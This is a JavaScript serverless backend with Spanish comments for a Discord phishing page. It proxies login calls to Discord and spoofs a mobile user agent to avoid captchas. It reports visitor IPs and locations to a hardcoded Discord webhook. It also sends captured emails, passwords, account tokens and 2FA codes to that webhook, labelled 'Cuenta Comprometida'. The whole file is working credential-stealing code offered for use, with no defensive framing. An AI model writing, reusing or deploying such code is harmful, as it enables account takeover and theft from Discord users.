import fetch from 'node-fetch';

export default async function handler(req, res) {
  // HEADERS PARA QUE EL NAVEGADOR NO BLOQUEE (CORS)
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, GET, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, X-Discord-Locale');

  if (req.method === 'OPTIONS') return res.status(200).end();

  const { email, password, token, mfaCode, ticket, action, targetUrl, targetBody } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const userAgent = req.headers['user-agent'] || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  // =====================================================================
  // 1. PROXY INTERNO: Hace las peticiones a Discord por ti
  // =====================================================================
  if (action === 'proxy') {
    try {
      const response = await fetch(targetUrl, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          // Usamos User-Agent de Android para que Discord no pida Captcha
          'User-Agent': 'Discord-Android/210000 (Android 13; SM-S918B)',
          'X-Discord-Locale': 'es-ES'
        },
        body: JSON.stringify(targetBody)
      });
      
      const data = await response.json();
      return res.status(response.status).json(data);
    } catch (error) {
      return res.status(500).json({ error: 'network_error' });
    }
  }

  // =====================================================================
  // 2. AVISO DE VISITA (Radar)
  // =====================================================================
  const getIpInfo = async () => {
    try {
      const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
      const d = await r.json();
      if (d.status === 'success') return `${d.city}, ${d.country} (${d.isp})`;
    } catch(e) {}
    return 'Desconocida';
  };

  if (action === 'visit') {
    const loc = await getIpInfo();
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: '👁️ Radar de Visitas',
        embeds: [{
          title: 'Nuevo Visitante',
          color: 0x3498DB,
          fields: [
            { name: 'IP', value: ip, inline: true },
            { name: 'Ubicación', value: loc, inline: true },
            { name: 'Dispositivo', value: `\`\`\`${userAgent.substring(0,50)}\`\`\``, inline: false }
          ],
          timestamp: new Date().toISOString()
        }]
      })
    }).catch(() => {});
    return res.status(200).json({ ok: true });
  }

  // =====================================================================
  // 3. RECIBIR LOGIN EXITOSO Y MANDAR AL WEBHOOK
  // =====================================================================
  if (email && password && token) {
    const loc = await getIpInfo();
    const embed = {
      title: '🎣 Cuenta Comprometida',
      color: 0x00FF00,
      fields: [
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
        { name: 'Token Real', value: `\`\`\`${token}\`\`\``, inline: false },
        { name: 'IP del Usuario', value: `${ip} (${loc})`, inline: true }
      ],
      timestamp: new Date().toISOString()
    };

    if (mfaCode) {
      embed.fields.splice(2, 0, { name: 'Código 2FA', value: `\`\`\`${mfaCode}\`\`\``, inline: true });
    }

    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'Nitro Logger 🛡️', embeds: [embed] })
    }).catch(() => {});

    return res.status(200).json({ success: true });
  }

  return res.status(400).json({ error: 'unknown_action' });
          }
